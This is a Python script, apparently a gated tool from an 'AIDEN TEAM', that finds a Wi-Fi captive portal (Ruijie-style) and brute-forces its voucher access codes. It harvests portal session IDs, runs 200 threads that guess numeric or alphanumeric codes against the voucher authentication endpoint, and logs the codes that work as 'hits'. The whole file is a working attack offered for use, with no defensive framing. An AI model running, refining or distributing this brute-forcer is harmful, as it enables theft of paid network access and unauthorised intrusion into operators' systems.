import requests
import random
import string
import time
import os
import threading
import re
import sys
import urllib3
from queue import Queue, Empty
from urllib.parse import urlparse, parse_qs, urljoin
from datetime import datetime

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ===============================
# CONFIGURATION
# ===============================
SHEET_ID = "1Q70YmRIpQRYkug1usAI9TCApjorEfel71NopPXrqThk" 
SHEET_CSV_URL = f"https://docs.google.com/spreadsheets/d/{SHEET_ID}/export?format=csv&gid=0"
LOCAL_KEYS_FILE = os.path.expanduser("~/.ruijie_approved_keys.txt")

SAVE_PATH = "/storage/emulated/0/zapya/hits.txt"
STATS_FILE = "/storage/emulated/0/zapya/total_stats.txt"

# အရောင်များ
B_CYAN = "\033[1;36m"; RESET = "\033[0m"; B_GREEN = "\033[1;32m"
B_RED = "\033[1;31m"; YELLOW = "\033[0;33m"; CYAN = "\033[0;36m"
MAGENTA = "\033[1;35m"; WHITE = "\033[1;37m"

# Performance Settings
NUM_THREADS = 200             
SESSION_POOL_SIZE = 50        
PER_SESSION_MAX = 300         
CODE_LENGTH = 6 
CHAR_SET = string.digits 

# ==============================
# GLOBALS & PERSISTENCE
# ==============================
session_pool = Queue()
valid_codes = [] 
tried_codes = set()
valid_lock = threading.Lock()
file_lock = threading.Lock()
DETECTED_BASE_URL = None
TOTAL_HITS = 0
CURRENT_CODE = ""
START_TIME = time.time()
stop_event = threading.Event()

# Load stats
if os.path.exists(STATS_FILE):
    try:
        with open(STATS_FILE, "r") as f:
            TOTAL_TRIED = int(f.read().strip())
    except: TOTAL_TRIED = 0
else: TOTAL_TRIED = 0

# ===============================
# KEY APPROVAL SYSTEM
# ===============================
def get_system_key():
    try: uid = os.getuid() if hasattr(os, 'getuid') else 1000
    except: uid = 1000
    try: username = os.getlogin()
    except: username = os.environ.get('USER', 'unknown')
    return f"{uid}{username}"

def fetch_authorized_keys():
    keys = []
    try:
        response = requests.get(SHEET_CSV_URL, timeout=10)
        if response.status_code == 200:
            lines = response.text.strip().split('\n')
            for line in lines:
                key = line.split(',')[0].strip().strip('"')
                if key: keys.append(key)
            with open(LOCAL_KEYS_FILE, 'w') as f: f.write('\n'.join(keys))
            return keys
    except:
        if os.path.exists(LOCAL_KEYS_FILE):
            with open(LOCAL_KEYS_FILE, 'r') as f:
                return [l.strip() for l in f if l.strip()]
    return keys

def check_approval():
    os.system('clear')
    print(f"{B_CYAN}╔══════════════════════════════════════════════════╗{RESET}")
    print(f"{B_CYAN}║{WHITE}    ___    _________  _______   _______  ___      {B_CYAN}║{RESET}")
    print(f"{B_CYAN}║{WHITE}   /   |  /  _/ __  \/ ____/ | / /_  __/   |/|    {B_CYAN}║{RESET}")
    print(f"{B_CYAN}║{WHITE}  / /| |  / // / / / / __/ /  |/ / / / / /|   /    {B_CYAN}║{RESET}")
    print(f"{B_CYAN}║{WHITE} / ___ |_/ // /_/ / /____/ /|  / / / / ___  /     {B_CYAN}║{RESET}")
    print(f"{B_CYAN}║{WHITE}/_/   |_/___/_____/_____/_/ |_/ /_/ /_/  |_|      {B_CYAN}║{RESET}")
    print(f"{B_CYAN}╠══════════════════════════════════════════════════╣{RESET}")
    print(f"{B_CYAN}║{MAGENTA}           A I D E N   T E A M   S Y S T E M      {B_CYAN}║{RESET}")
    print(f"{B_CYAN}╚══════════════════════════════════════════════════╝{RESET}")
    
    my_key = get_system_key()
    approved_keys = fetch_authorized_keys()
    
    if my_key in approved_keys:
        print(f"\n{B_GREEN}  [✓] STATUS: ACCESS GRANTED!{RESET}")
        time.sleep(1.5)
        return True
    else:
        print(f"\n{B_RED}  [❌] ACCESS DENIED{RESET}")
        print(f"  {YELLOW}Contact Admin: {WHITE}@aiden2410")
        print(f"  {YELLOW}Your Key     : {B_CYAN}{my_key}{RESET}")
        return False

# ===============================
# UTILITY FUNCTIONS
# ===============================
def save_progress():
    try:
        os.makedirs(os.path.dirname(STATS_FILE), exist_ok=True)
        with file_lock:
            with open(STATS_FILE, "w") as f: f.write(str(TOTAL_TRIED))
    except: pass

def print_header():
    print(f"{B_CYAN}══════════════════════════════════════════════════{RESET}")
    print(f"{WHITE}              A I D E N   T E A M                 {RESET}")
    print(f"{B_CYAN}══════════════════════════════════════════════════{RESET}")

def select_mode():
    os.system('clear')
    print_header()
    print(f"\n{CYAN}┌───[ SELECT SCAN MODE ]{RESET}")
    print(f"{CYAN}│{RESET} {YELLOW}[1]{RESET} Scan 6-Digit")
    print(f"{CYAN}│{RESET} {YELLOW}[2]{RESET} Scan 7-Digit")
    print(f"{CYAN}│{RESET} {YELLOW}[3]{RESET} Scan 8-Digit")
    print(f"{CYAN}│{RESET} {YELLOW}[4]{RESET} Scan 9-Digit")
    print(f"{CYAN}│{RESET} {YELLOW}[5]{RESET} Voucher Mode (7-Char Alpha-Num)") # ပုံစံသစ်
    print(f"{CYAN}└───╼{RESET}")
    
    choice = input(f"\n{B_CYAN}  Selection > {RESET}")
    global CODE_LENGTH, CHAR_SET
    if choice == "2": CODE_LENGTH = 7
    elif choice == "3": CODE_LENGTH = 8
    elif choice == "4": CODE_LENGTH = 9
    elif choice == "5":
        # ပုံထဲက 4ueez2x အတိုင်း စာလုံးအသေး + ဂဏန်း (၇ လုံး)
        CODE_LENGTH = 7 
        CHAR_SET = string.ascii_lowercase + string.digits
    else:
        CODE_LENGTH = 6
        CHAR_SET = string.digits
    
    print(f"\n{B_GREEN}  [!] Initializing Turbo Core...{RESET}")
    time.sleep(1)

# ==============================
# SCANNER CORE
# ==============================
def get_sid_from_gateway():
    global DETECTED_BASE_URL
    s = requests.Session()
    try:
        r1 = s.get("http://connectivitycheck.gstatic.com/generate_204", allow_redirects=True, timeout=5)
        path_match = re.search(r"location\.href\s*=\s*['\"]([^'\"]+)['\"]", r1.text)
        final_url = urljoin(r1.url, path_match.group(1)) if path_match else r1.url
        if path_match:
            r2 = s.get(final_url, timeout=5)
            final_url = r2.url
        parsed = urlparse(final_url)
        DETECTED_BASE_URL = f"{parsed.scheme}://{parsed.netloc}"
        sid = parse_qs(parsed.query).get('sessionId', [None])[0]
        return sid
    except: return None

def session_refiller():
    while not stop_event.is_set():
        try:
            if session_pool.qsize() < SESSION_POOL_SIZE:
                sid = get_sid_from_gateway()
                if sid: session_pool.put({'sessionId': sid, 'left': PER_SESSION_MAX})
            time.sleep(0.5)
        except: time.sleep(2)

def worker_thread():
    global TOTAL_TRIED, TOTAL_HITS, CURRENT_CODE
    thr_session = requests.Session()
    headers = {'Content-Type': 'application/json', 'Connection': 'keep-alive'}
    while not stop_event.is_set():
        try:
            if not DETECTED_BASE_URL:
                time.sleep(1); continue
            try: slot = session_pool.get(timeout=2)
            except Empty: continue
            sid = slot.get('sessionId')
            
            code = ''.join(random.choices(CHAR_SET, k=CODE_LENGTH))
            
            if code in tried_codes: continue
            tried_codes.add(code)
            CURRENT_CODE = code
            
            r = thr_session.post(f"{DETECTED_BASE_URL}/api/auth/voucher/", 
                                 json={'accessCode': code, 'sessionId': sid, 'apiVersion': 1}, 
                                 headers=headers, timeout=6)
            TOTAL_TRIED += 1
            if TOTAL_TRIED % 100 == 0: save_progress()
            
            if "true" in r.text.lower():
                with valid_lock:
                    if code not in valid_codes:
                        valid_codes.append(code)
                        TOTAL_HITS += 1
                        save_locally(code, sid)
            
            if r.status_code not in (401, 403):
                slot['left'] -= 1
                if slot['left'] > 0: session_pool.put(slot)
        except: pass

def save_locally(code, sid):
    ts = datetime.now().strftime("%H:%M:%S")
    try:
        os.makedirs(os.path.dirname(SAVE_PATH), exist_ok=True)
        with file_lock:
            with open(SAVE_PATH, "a") as f: f.write(f"{ts} | {code} | SID: {sid}\n")
    except: pass

def live_dashboard():
    while not stop_event.is_set():
        os.system('clear')
        elapsed = time.time() - START_TIME
        speed = (TOTAL_TRIED / elapsed) if elapsed > 0 else 0
        print_header()
        print(f" {WHITE}[Σ] TOTAL TRIED {RESET} : {CYAN}{TOTAL_TRIED:,}")
        print(f" {WHITE}[★] FOUND HITS  {RESET} : {B_GREEN}{TOTAL_HITS}")
        print(f" {WHITE}[⚡] LIVE SPEED  {RESET} : {YELLOW}{speed:.1f} c/s")
        print(f" {WHITE}[>] CURRENT     {RESET} : {WHITE}{CURRENT_CODE}") 
        print(f"{B_CYAN}──────────────────────────────────────────────────{RESET}")
        mode_str = f'Voucher (7L)' if CODE_LENGTH == 7 and len(CHAR_SET) > 10 else f'Digital {CODE_LENGTH}L'
        print(f" {WHITE}[MODE]{RESET} : {MAGENTA}{mode_str}{RESET}")
        print(f" {WHITE}[RECENT]{RESET}:")
        for c in valid_codes[-3:]: print(f"  {B_GREEN}✔ {c}{RESET}")
        print(f"{B_CYAN}──────────────────────────────────────────────────{RESET}")
        print(f" {B_RED}Press CTRL+C to Safe Exit{RESET}")
        time.sleep(1.0)

# ==============================
# ENTRY POINT
# ==============================
if __name__ == "__main__":
    if check_approval():
        select_mode()
        try:
            threading.Thread(target=session_refiller, daemon=True).start()
            threading.Thread(target=live_dashboard, daemon=True).start()
            for _ in range(NUM_THREADS):
                threading.Thread(target=worker_thread, daemon=True).start()
            while True: time.sleep(1)
        except KeyboardInterrupt:
            stop_event.set()
            save_progress()
            print(f"\n\n{B_RED}[!] Session Terminated. Results Saved.{RESET}")
    else:
        sys.exit()
